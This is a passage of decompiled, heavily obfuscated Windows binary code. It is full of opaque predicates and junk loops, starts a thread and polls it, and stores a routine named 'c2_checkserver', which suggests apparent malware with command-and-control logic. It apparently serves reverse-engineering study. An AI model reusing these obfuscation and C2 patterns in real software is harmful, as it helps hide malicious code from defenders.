                                   (uVar38 * 0x22ca4800 | uVar38 * -0x18fba6b7 >> 0x15)))) {
                *(undefined8 *)(puVar36 + -8) = 0x1400831fe;
                lVar20 = FUN_1400a69b0();
                lVar20 = -lVar20;
                puVar28 = (uint *)(puVar36 + lVar20);
                *(undefined8 *)(puVar36 + lVar20 + -8) = 0x14008320e;
                lVar21 = FUN_1400a69b0();
                lVar21 = -lVar21;
                pdVar32 = (double *)(puVar36 + lVar21 + lVar20);
                *(undefined8 *)(puVar36 + lVar21 + lVar20 + -8) = 0x14008321e;
                lVar22 = FUN_1400a69b0();
                lVar22 = -lVar22;
                *puVar28 = 0x2aa52ca7;
                uVar14 = (*puVar28 ^ 0x8eff8877) * -0x61c8864f;
                uVar14 = uVar14 ^ uVar14 >> 7;
                *pdVar32 = (double)(int)uVar14;
                *puVar28 = (uint)(longlong)*pdVar32;
                puVar36[lVar22 + lVar21 + lVar20] = 0x3c;
                puVar36[lVar22 + lVar21 + lVar20 + 1] = 0x4b;
                puVar36[lVar22 + lVar21 + lVar20 + 2] = 100;
                puVar36[lVar22 + lVar21 + lVar20 + 3] = 0x6c;
                uVar43 = CONCAT44(uVar14,uVar14);
                *(undefined8 *)(puVar36 + lVar22 + lVar21 + lVar20 + -8) = 0x140083278;
                lVar23 = FUN_1400a69b0();
                puVar34 = puVar36 + -lVar23 + lVar22 + lVar21 + lVar20;
                *(undefined8 *)(puVar36 + -lVar23 + lVar22 + lVar21 + lVar20) = uVar43;
              }
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) = (int)auStack_68 + iVar13 + 0x1169131;
            lVar18 = lVar18 + 0x800;
            *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) = (int)auStack_68 + iVar13 + -0x454cb9b
            ;
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4);
            uVar27 = (int)auStack_68 + 0x14eb + iVar13;
            bVar48 = (uVar14 ^ uVar27) + (uVar14 & uVar27) * 2 == uVar14 + uVar27;
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x500ec9f5;
            uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x500ec9f5;
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar27) + 0xb28c81a ^ 0xa3f7f
                 ) * 0x17bb2800 >> 0x17 & 1) == 0) {
              bVar48 = bVar48 && uVar14 + 0xf3cf7e15 + (uVar14 ^ uVar14 + 0xf3cf7e15) * -0xc3081eb
                                 == uVar37 + 0xf3cf7e15 +
                                    (uVar37 ^ uVar37 + 0xf3cf7e15) * -0xc3081eb;
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x83850ffd;
            uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x83850ffd;
            uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x3a09bee9;
            uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x3a09bee9;
            puVar35 = puVar34;
            if (!(bool)((bVar48 | uVar14 + 0xb2719ddc + (uVar14 ^ uVar14 + 0xb2719ddc) * -0x4d8e6223
                                  == uVar27 + 0xb2719ddd +
                                     (uVar27 ^ uVar27 + 0xb2719ddc) * -0x4d8e6223) &
                       (bVar48 | uVar37 + 0xa7db73e5 + (uVar37 ^ uVar37 + 0xa7db73e5) * -0x58248c1b
                                 == uVar42 + 0xa7db73e5 +
                                    (uVar42 ^ uVar42 + 0xa7db73e5) * -0x58248c1b))) {
              *(undefined8 *)(puVar34 + -8) = 0x140083453;
              lVar20 = FUN_1400a69b0();
              lVar20 = -lVar20;
              puVar28 = (uint *)(puVar34 + lVar20);
              *(undefined8 *)(puVar34 + lVar20 + -8) = 0x140083463;
              lVar21 = FUN_1400a69b0();
              lVar21 = -lVar21;
              pdVar32 = (double *)(puVar34 + lVar21 + lVar20);
              *(undefined8 *)(puVar34 + lVar21 + lVar20 + -8) = 0x140083473;
              lVar22 = FUN_1400a69b0();
              lVar22 = -lVar22;
              *puVar28 = 0x6a82bbf7;
              uVar14 = (*puVar28 ^ 0x3d28bff2) * -0x61c8864f;
              uVar14 = uVar14 ^ uVar14 >> 7;
              *pdVar32 = (double)(int)uVar14;
              *puVar28 = (uint)(longlong)*pdVar32;
              puVar34[lVar22 + lVar21 + lVar20] = 0x10;
              puVar34[lVar22 + lVar21 + lVar20 + 1] = 0x1e;
              puVar34[lVar22 + lVar21 + lVar20 + 2] = 0x7d;
              puVar34[lVar22 + lVar21 + lVar20 + 3] = 0x5f;
              uVar43 = CONCAT44(uVar14,uVar14);
              *(undefined8 *)(puVar34 + lVar22 + lVar21 + lVar20 + -8) = 0x1400834cd;
              lVar23 = FUN_1400a69b0();
              puVar35 = puVar34 + -lVar23 + lVar22 + lVar21 + lVar20;
              *(undefined8 *)(puVar34 + -lVar23 + lVar22 + lVar21 + lVar20) = uVar43;
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d4) = (int)auStack_68 + iVar13 + 0x6f23cdf9
            ;
            *(code **)((longlong)auStack_68 + lVar17 + 0xe78) = lstrcpynW_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xe78);
            *(undefined8 *)(puVar35 + -0x28) = 0x14008350f;
            (*UNRECOVERED_JUMPTABLE_00)(lVar18,lVar19,0x200);
            uVar43 = *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfd8);
            lVar18 = *(longlong *)((longlong)auStack_68 + lVar17 + 0xff8);
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x23626e46;
            uVar27 = uVar14 + 0x533b1f6c;
            if ((uVar27 + (uVar14 ^ uVar27) * 0x533b1f6d >> 3 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0x67bb0e1 ^ 0x802f02c6) * -0x5a6ec800 >> 0x11
                & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) = (int)auStack_68 + iVar13 + 0x1d087377
            ;
            *(code **)((longlong)auStack_68 + lVar17 + 0xe98) = lstrcpynA_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xe98);
            *(undefined8 *)(puVar35 + -0x28) = 0x1400836bc;
            (*UNRECOVERED_JUMPTABLE_00)(lVar18 + 0xc00,uVar43,0x10);
            *(undefined4 *)(*(longlong *)((longlong)auStack_68 + lVar17 + 0xff8) + 0xc10) = 3;
            uVar43 = *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xff8);
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0xec969e69 ^ 0x27c6f8d2) * -0x7cca2800 >>
                 0x1e & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) =
                 (int)auStack_68 + iVar13 + -0x5d05de13;
            *(code **)((longlong)auStack_68 + lVar17 + 0xe10) = CreateThread_exref;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xe10);
            *(undefined4 *)(puVar35 + -0x10) = 0;
            *(undefined8 *)(puVar35 + -8) = 0;
            *(undefined8 *)(puVar35 + -0x38) = 0x140083791;
            uVar43 = (*UNRECOVERED_JUMPTABLE_00)(0,0,FUN_140089260,uVar43);
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13) + 0xa1bb7c5b ^ 0xb89d2503) * 0x32cac800 >> 0x1d
                & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xf48) = 0x140083849;
              UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xf48);
                    /* WARNING: Could not recover jumptable at 0x000140083847. Too many branches */
                    /* WARNING: Treating indirect jump as call */
              (*UNRECOVERED_JUMPTABLE_00)
                        (UNRECOVERED_JUMPTABLE_00,uVar14,
                         *(undefined4 *)((longlong)auStack_68 + lVar17 + 0x14ec));
              return;
            }
            if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                  (int)auStack_68 + 0x14eb + iVar13 ^ 0x1b0f13bb) * 0x2f2fee80 >> 0x19 & 1) != 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
              } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + iVar13 + 0x75a0b32f
            ;
            *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfd0) = uVar43;
            while( true ) {
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                       (int)auStack_68 + 0x14eb + iVar13 ^ 0x607d8597;
              if (((uVar14 * 0x16a61380 ^ uVar14 * 0x2c2d4c27 >> 0xd) >> 0xf & 1) != 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              }
              if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                    (int)auStack_68 + 0x14eb + iVar13 ^ 0x68125333) * -0x7c2696d7 >> 0xe & 1) != 0)
              {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) =
                   (int)auStack_68 + iVar13 + -0x216c57e5;
              pvVar31 = DAT_1400bb7c8;
              if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                    (int)auStack_68 + 0x14eb + iVar13) + 0x64222a97 ^ 0xb6d9185) * 0x7dd89800 >>
                   0x18 & 1) != 0) {
                uVar27 = (int)auStack_68 + 0x14eb + iVar13;
                iVar15 = uVar27 * 0x9e37;
                uVar37 = iVar15 + 0x732c;
                uVar14 = iVar15 + 0xa45b;
                bVar48 = ((uVar37 ^ (uVar37 & 0xffff) >> 7) * 0xf301 + 0x4acc & 0xffff) ==
                         ((uVar14 ^ (uVar14 & 0xffff) >> 7) * 0xf301 + 0xf30 & 0xffff);
                uVar14 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x2755b49cU ^ 0xc162226a
                ;
                uVar37 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x2755b49cU ^ 0xc162226a
                ;
                uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar27 ^ 0xd900b593;
                if ((uVar27 + 0x245d27a0 + (uVar27 ^ uVar27 + 0x245d27a0) * 0x245d27a1 >> 0x18 & 1)
                    == 0) {
                  bVar48 = bVar48 && (uVar14 * -0x43484800 | uVar14 * -0x19c86909 >> 0x15) ==
                                     (uVar37 * -0x43484800 | uVar37 * -0x19c86909 >> 0x15);
                }
                uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x2c43a82d;
                uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x2c43a82d;
                uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x63a873d4;
                uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x63a873d4;
                puVar36 = puVar35;
                if (!(bool)((bVar48 | (uVar14 * 0x445d4d80 ^ uVar14 * 0x2288ba9b >> 0xd) ==
                                      (uVar27 * 0x445d4d80 ^ uVar27 * 0x2288ba9b >> 0xd) + 1) &
                           (bVar48 | (uVar37 * -0x46fc2680 ^ uVar37 * -0x5c8df84d >> 0xd) ==
                                     (uVar42 * -0x46fc2680 ^ uVar42 * -0x5c8df84d >> 0xd)))) {
                  *(undefined8 *)(puVar35 + -8) = 0x140083bf6;
                  lVar18 = FUN_1400a69b0();
                  lVar18 = -lVar18;
                  puVar28 = (uint *)(puVar35 + lVar18);
                  *(undefined8 *)(puVar35 + lVar18 + -8) = 0x140083c06;
                  lVar19 = FUN_1400a69b0();
                  lVar19 = -lVar19;
                  pdVar32 = (double *)(puVar35 + lVar19 + lVar18);
                  *(undefined8 *)(puVar35 + lVar19 + lVar18 + -8) = 0x140083c16;
                  lVar20 = FUN_1400a69b0();
                  lVar20 = -lVar20;
                  *puVar28 = 0xe0edffca;
                  uVar14 = (*puVar28 ^ 0xff67bca5) * -0x61c8864f;
                  uVar14 = uVar14 ^ uVar14 >> 7;
                  *pdVar32 = (double)(int)uVar14;
                  *puVar28 = (uint)(longlong)*pdVar32;
                  puVar35[lVar20 + lVar19 + lVar18] = 0x2f;
                  puVar35[lVar20 + lVar19 + lVar18 + 1] = 0x65;
                  puVar35[lVar20 + lVar19 + lVar18 + 2] = 0x11;
                  puVar35[lVar20 + lVar19 + lVar18 + 3] = 0xd;
                  uVar43 = CONCAT44(uVar14,uVar14);
                  *(undefined8 *)(puVar35 + lVar20 + lVar19 + lVar18 + -8) = 0x140083c72;
                  lVar21 = FUN_1400a69b0();
                  puVar36 = puVar35 + -lVar21 + lVar20 + lVar19 + lVar18;
                  *(undefined8 *)(puVar35 + -lVar21 + lVar20 + lVar19 + lVar18) = uVar43;
                }
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                  puVar35 = puVar36;
                } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              }
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                       (int)auStack_68 + 0x14eb + iVar13 ^ 0x563b309;
              uVar27 = uVar14 + 0x81fa183c;
              if ((uVar27 + (uVar14 ^ uVar27) * -0x7e05e7c3 >> 0xe & 1) != 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) =
                   (int)auStack_68 + iVar13 + -0x3eb86fe7;
              *(undefined8 *)(puVar35 + -0x28) = 0x140083d84;
              DVar16 = WaitForSingleObject(pvVar31,0);
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                       (int)auStack_68 + 0x14eb + iVar13 ^ 0x21f17291;
              uVar27 = uVar14 + 0x75f66ca4;
              if ((uVar27 + (uVar14 ^ uVar27) * 0x75f66ca5 >> 0x12 & 1) != 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              }
              if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                    (int)auStack_68 + 0x14eb + iVar13) + 0x22bc2063 ^ 0x998b5cd1) * -0x441a6800 >>
                   0x16 & 1) != 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14d4) =
                   (int)auStack_68 + iVar13 + -0x9f6c605;
              if (DVar16 != 0x102) break;
              uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                       (int)auStack_68 + 0x14eb + iVar13 ^ 0xafed8371;
              if (((uVar14 * 0x43e42380 ^ uVar14 * 0x5087c847 >> 0xd) >> 0xe & 1) != 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              }
              if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                    (int)auStack_68 + 0x14eb + iVar13 ^ 0x835eff7f) * 0x31dedb80 >> 0x17 & 1) != 0)
              {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) =
                   (int)auStack_68 + iVar13 + 0xb15eedd;
              if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                    (int)auStack_68 + 0x14eb + iVar13) + 0x328e0858 ^ 0x3f65942f) * 0x5ce3b800 >>
                   0x1c & 1) != 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) =
                   (int)auStack_68 + iVar13 + -0x2198b5f7;
              uVar37 = (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + 0x1c6aed61) -
                       (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + 0x1c6aed61);
              uVar27 = ((*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) -
                        (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + -0x228798b7)) +
                        0xdd786750U & 7) + uVar37 ^ uVar37;
              uVar14 = uVar27 + uVar37;
              if (uVar37 == 0) {
                uVar14 = uVar27;
              }
              UNRECOVERED_JUMPTABLE_00 = (code *)(&PTR_LAB_1400a8490)[(int)uVar14];
              *(undefined8 *)(puVar35 + -0x28) = 0x140084126;
              iVar15 = (*UNRECOVERED_JUMPTABLE_00)((longlong)auStack_68 + lVar17 + 0x5d8,0x200);
              if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                    (int)auStack_68 + 0x14eb + iVar13) + 0xc8c7cb2d ^ 0x48f4fd38) * -0x7fccc9eb >>
                   0x1b & 1) != 0) {
                uVar14 = 0;
                do {
                  uVar14 = uVar14 + 1;
                } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
              }
              *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) =
                   (int)auStack_68 + iVar13 + -0x3abeaa57;
              if (iVar15 != 0) {
                puVar36 = puVar35;
                if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                      (int)auStack_68 + 0x14eb + iVar13) + 0x7d75b62a ^ 0x38a6f974) * 0x45d34f5f >>
                     0x1c & 1) != 0) {
                  uVar14 = 0;
                  do {
                    uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4);
                    uVar45 = (ulonglong)uVar27;
                    uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^
                             (int)auStack_68 + 0x14eb + iVar13 ^ 0xdfa21496;
                    uVar37 = DAT_1400c3820 + (uVar37 * 0x49e78480 ^ uVar37 * -0x316c30f7 >> 0xd);
                    uVar29 = (ulonglong)*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) * 0x34;
                    uVar30 = (ulonglong)DAT_1400c3820 * 0x10;
                    uVar41 = uVar29 + uVar45 * 8 + uVar30;
                    uVar40 = uVar29 % 0xfb + uVar45 * 8 +
                             SUB168(ZEXT416(uVar27) * (undefined1  [16])0x8 *
                                    ZEXT816(0x105197f7d734042),8) * -0xfb + uVar30 % 0xfb;
                    auVar7._8_8_ = 0;
                    auVar7._0_8_ = uVar40;
                    auVar8._8_8_ = 0;
                    auVar8._0_8_ = uVar41;
                    uVar30 = uVar29 % 0x1fd + uVar45 * 8 +
                             SUB168(ZEXT416(uVar27) * (undefined1  [16])0x8 *
                                    ZEXT816(0x80c121b28bd1bb),8) * -0x1fd + uVar30 % 0x1fd;
                    auVar9._8_8_ = 0;
                    auVar9._0_8_ = uVar30;
                    bVar48 = uVar41 % 0xfb ==
                             uVar40 + SUB168(auVar7 * ZEXT816(0x105197f7d734042),8) * -0xfb &&
                             (((int)uVar41 + SUB164(auVar8 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd ^
                              (int)uVar30 + SUB164(auVar9 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd) &
                             0xffffU) == 0;
                    uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x88a0f2cc;
                    uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x88a0f2cc;
                    if (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^
                          (int)auStack_68 + 0x14eb + iVar13 ^ 0x1836) * -0x68edc839 >> 0xd & 1) == 0
                       ) {
                      bVar48 = bVar48 && (uVar27 * 0x6207c380 ^ uVar27 * 0x70c40f87 >> 0xd) ==
                                         (uVar42 * 0x6207c380 ^ uVar42 * 0x70c40f87 >> 0xd);
                    }
                    uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xf015d0c2;
                    uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xf015d0c2;
                    uVar38 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xb5d069a9;
                    uVar46 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xb5d069a9;
                    puVar36 = puVar35;
                    DAT_1400c3820 = uVar37;
                    if (!(bool)((bVar48 | (uVar27 * -0x9f54980 ^ uVar27 * 0x6bec156d >> 0xd) ==
                                          (uVar42 * -0x9f54980 ^ uVar42 * 0x6bec156d >> 0xd) + 1) &
                               (bVar48 | uVar38 + 0x1ac342d2 +
                                         (uVar38 ^ uVar38 + 0x1ac342d2) * 0x1ac342d3 ==
                                         uVar46 + 0x1ac342d2 +
                                         (uVar46 ^ uVar46 + 0x1ac342d2) * 0x1ac342d3))) {
                      *(undefined8 *)(puVar35 + -8) = 0x140084492;
                      lVar18 = FUN_1400a69b0();
                      lVar18 = -lVar18;
                      puVar28 = (uint *)(puVar35 + lVar18);
                      *(undefined8 *)(puVar35 + lVar18 + -8) = 0x1400844a2;
                      lVar19 = FUN_1400a69b0();
                      lVar19 = -lVar19;
                      pdVar32 = (double *)(puVar35 + lVar19 + lVar18);
                      *(undefined8 *)(puVar35 + lVar19 + lVar18 + -8) = 0x1400844b2;
                      lVar20 = FUN_1400a69b0();
                      lVar20 = -lVar20;
                      *puVar28 = 0x4664813c;
                      uVar27 = (*puVar28 ^ 0x964e9b3f) * -0x61c8864f;
                      uVar27 = uVar27 ^ uVar27 >> 7;
                      *pdVar32 = (double)(int)uVar27;
                      *puVar28 = (uint)(longlong)*pdVar32;
                      puVar35[lVar20 + lVar19 + lVar18] = 0x42;
                      puVar35[lVar20 + lVar19 + lVar18 + 1] = 0x59;
                      puVar35[lVar20 + lVar19 + lVar18 + 2] = 9;
                      puVar35[lVar20 + lVar19 + lVar18 + 3] = 0x7b;
                      uVar43 = CONCAT44(uVar27,uVar27);
                      *(undefined8 *)(puVar35 + lVar20 + lVar19 + lVar18 + -8) = 0x14008450c;
                      lVar21 = FUN_1400a69b0();
                      puVar36 = puVar35 + -lVar21 + lVar20 + lVar19 + lVar18;
                      *(undefined8 *)(puVar35 + -lVar21 + lVar20 + lVar19 + lVar18) = uVar43;
                    }
                    uVar14 = uVar14 + 1;
                    puVar35 = puVar36;
                  } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                }
                uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                         (int)auStack_68 + 0x14eb + iVar13 ^ 0x1d90a772;
                uVar27 = uVar14 + 0xf1d44769;
                puVar35 = puVar36;
                if ((uVar27 + (uVar14 ^ uVar27) * -0xe2bb897 >> 0x10 & 1) != 0) {
                  uVar14 = 0;
                  do {
                    uVar14 = uVar14 + 1;
                  } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                  bVar48 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) ==
                           *(int *)((longlong)auStack_68 + lVar17 + 0x14e4);
                  uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x848866eb;
                  uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x848866eb;
                  uVar37 = (*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^
                            (int)auStack_68 + 0x14eb + iVar13 ^ 0x304934a4) * 0x5ff64a35;
                  if (((uVar37 >> 0x1d ^ uVar37 >> 9) & 1) == 0) {
                    bVar48 = bVar48 && uVar14 + 0xebe97e8f +
                                       (uVar14 ^ uVar14 + 0xebe97e8f) * -0x14168171 ==
                                       uVar27 + 0xebe97e8f +
                                       (uVar27 ^ uVar27 + 0xebe97e8f) * -0x14168171;
                  }
                  uVar14 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xf1eabcf1U ^
                           0x5cf32b67;
                  uVar27 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0xf1eabcf1U ^
                           0x5cf32b67;
                  uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x53fe493b;
                  uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x53fe493b;
                  if (!(bool)((bVar48 | (uVar14 * -0x33434800 | uVar14 * -0x52e66869 >> 0x15) ==
                                        (uVar27 * -0x33434800 | uVar27 * -0x52e66869 >> 0x15) + 1) &
                             (bVar48 | (uVar37 * -0x42a72880 ^ uVar37 * 0x597ab1af >> 0xd) ==
                                       (uVar42 * -0x42a72880 ^ uVar42 * 0x597ab1af >> 0xd)))) {
                    *(undefined8 *)(puVar36 + -8) = 0x140084733;
                    lVar18 = FUN_1400a69b0();
                    lVar18 = -lVar18;
                    puVar28 = (uint *)(puVar36 + lVar18);
                    *(undefined8 *)(puVar36 + lVar18 + -8) = 0x140084743;
                    lVar19 = FUN_1400a69b0();
                    lVar19 = -lVar19;
                    pdVar32 = (double *)(puVar36 + lVar19 + lVar18);
                    *(undefined8 *)(puVar36 + lVar19 + lVar18 + -8) = 0x140084753;
                    lVar20 = FUN_1400a69b0();
                    lVar20 = -lVar20;
                    *puVar28 = 0x9f3b9934;
                    uVar14 = (*puVar28 ^ 0xd7dcd9a5) * -0x61c8864f;
                    uVar14 = uVar14 ^ uVar14 >> 7;
                    *pdVar32 = (double)(int)uVar14;
                    *puVar28 = (uint)(longlong)*pdVar32;
                    puVar36[lVar20 + lVar19 + lVar18] = 0x7e;
                    puVar36[lVar20 + lVar19 + lVar18 + 1] = 0x3a;
                    puVar36[lVar20 + lVar19 + lVar18 + 2] = 0x29;
                    puVar36[lVar20 + lVar19 + lVar18 + 3] = 0x7c;
                    uVar43 = CONCAT44(uVar14,uVar14);
                    *(undefined8 *)(puVar36 + lVar20 + lVar19 + lVar18 + -8) = 0x1400847ad;
                    lVar21 = FUN_1400a69b0();
                    puVar35 = puVar36 + -lVar21 + lVar20 + lVar19 + lVar18;
                    *(undefined8 *)(puVar36 + -lVar21 + lVar20 + lVar19 + lVar18) = uVar43;
                  }
                }
                *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) =
                     (int)auStack_68 + iVar13 + 0x2d004f7b;
                if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                      (int)auStack_68 + 0x14eb + iVar13) + 0xbd6a2d6c ^ 0xf2b767ba) * -0x15a94800 >>
                     0x16 & 1) != 0) {
                  uVar14 = 0;
                  do {
                    uVar14 = uVar14 + 1;
                  } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                }
                *(int *)((longlong)auStack_68 + lVar17 + 0x14d4) =
                     (int)auStack_68 + iVar13 + -0x58f2f72d;
                lVar18 = (longlong)auStack_68 + lVar17 + 0x5d8;
                uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                         (int)auStack_68 + 0x14eb + iVar13 ^ 0xdf1a327a;
                uVar27 = uVar14 + 0xfea1f895;
                if ((uVar27 + (uVar14 ^ uVar27) * -0x15e076b >> 0x1a & 1) != 0) {
                  uVar14 = 0;
                  do {
                    uVar14 = uVar14 + 1;
                  } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                  *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xf00) = 0x14008493a;
                    /* WARNING: Could not recover jumptable at 0x000140084938. Too many branches */
                    /* WARNING: Treating indirect jump as call */
                  (**(code **)((longlong)auStack_68 + lVar17 + 0xf00))
                            (lVar18,DAT_1400ab0f8,uVar14,
                             *(undefined4 *)((longlong)auStack_68 + lVar17 + 0x14ec));
                  return;
                }
                if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                      (int)auStack_68 + 0x14eb + iVar13) + 0xc936c7d0 ^ 0xaa2f5b14) * -0x3319d800 >>
                     0x15 & 1) != 0) {
                  uVar14 = 0;
                  do {
                    uVar14 = uVar14 + 1;
                  } while (uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1);
                }
                *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) =
                     (int)auStack_68 + iVar13 + 0x167584af;
                *(code **)((longlong)auStack_68 + lVar17 + 0xe50) = c2_checkserver;
